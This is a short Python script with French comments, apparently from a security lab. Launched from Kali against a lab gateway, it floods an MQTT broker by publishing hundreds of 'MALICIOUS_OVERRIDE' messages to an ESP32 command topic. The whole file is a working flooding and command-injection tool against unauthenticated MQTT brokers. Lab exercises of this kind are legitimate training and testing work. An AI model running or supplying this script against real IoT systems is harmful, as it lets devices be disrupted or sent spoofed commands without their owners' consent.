"""Flood / injection de commandes MQTT (à lancer depuis Kali, cible = passerelle du labo).

    python3 mqtt_flood.py <IP_PASSERELLE> [nombre_messages]
"""
import sys
import time

import paho.mqtt.client as mqtt

host = sys.argv[1]
count = int(sys.argv[2]) if len(sys.argv) > 2 else 600

try:
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="kali-attacker")
except AttributeError:  # paho-mqtt 1.x
    client = mqtt.Client(client_id="kali-attacker")

client.connect(host, 1883, 60)
client.loop_start()
for i in range(count):
    client.publish("iot/esp32/cmd", f"MALICIOUS_OVERRIDE_{i}")
    time.sleep(0.005)
client.loop_stop()
client.disconnect()
print(f"{count} messages malveillants publiés sur iot/esp32/cmd")
